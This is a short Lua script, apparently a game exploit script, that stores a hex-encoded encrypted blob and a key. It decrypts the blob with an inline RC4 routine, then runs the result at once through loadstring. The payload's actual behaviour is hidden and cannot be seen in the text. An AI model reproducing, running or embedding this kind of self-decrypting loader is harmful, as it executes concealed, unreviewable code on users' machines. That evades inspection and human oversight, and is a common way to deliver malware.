--[[ ⚓ El Capitan on top ]]
local k="b6627cf88131f1c71845328d0a7d5f8fbc5360e39acadcf5036af0107e0d8e59"
local d="04f62a4454107903c8175f65abdb22b04c5e10a5fa72654af1546648aed10622891f513f86d8fb2afb3ec4c26613f3adfdd53061b01c9cf7b65d8e85f2420718389f4391c574cb7bd20e56bb240c66409c9608a0506f39670ecd7dace1b6c4bec5246bff6bc67ec77713495192a5908e43ec0e3522eeec5afc9c343ec33ecb9b2360b57ac6c94895f3eff149699ac4371d12e63d89e8b11e731f620798566c58de3f931eedcf9c08d03314bb7ddba9039ed45011a6280bc88c8314f03e2acbe1b5c94cb87a831fe6cbbdd4e5e85343c2ac551d14c594120fe4b05cb286c37272b1aa7ffbab6617b4ac451734ebecb8e78137416bbbfda712134efdbe2632519d5ce246c1ddca61f57e528a7583a86c3b87da4f8182b31eb2a57ba416ef8d88e15f5ea1cf672b35e73962c634e6d55c99aa3b27987e56ffbe1241529db85b13da24a80169ca74e7fd5006e9a73c8d9c69961a2fd30cc055103fa1fbc34cd42ca78cc3e6cf1f1955bc48fe702bd99eb70f56c364cd3ebb364ab02ce43c4fac7c1cff7f4a5a880adbd3d2a97ac443679568361b577fed694a83247b0ab2c3994b61a45d5d659920e4edc7be6b9de6c9fda24929cd0fe487980546ac0fa603f9099b7b54d9c175faf12883a4fc630a09d31bdefac17a109d1c0f11e8ce0411891a4baeacc5ec5d962f72defc85a6f1936ab5258c9825cd87a0ec973493a5efff7eb32a545a9a07c918190f7d6541730819b1da577c3edd2919e17d3a4e89e14167e33f27e694fe208ce1ea79c0d5fe4c893ca7a8be81bfe7d824cdcf5f3f7d61be1bf9b32d14cbb05fa29f032ff6049a26b22aa0de2dc80ba76e3521b69d0fb668c6c54635cc8163031c2919c97ac430eec24674dcce28da3d1525792036f33c82a41b83a1e54d227b7cb96b0f38a1adfdfe94d163b7b2a9af7493dfb9f14166b9278d2c3cb35ebadeb4ad87a6be9254df7dd7320735092311bf259015a93d5c41600adabe2940c66b9cddc7c3408130d4fd8945cd5631ab39df8001d5e8abab0089fd46eaebe726d9428860aadb845c55432862e4548ad38b751a3f7a81dbbd9989d697374cb8a277006eadae1065e9df619f"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
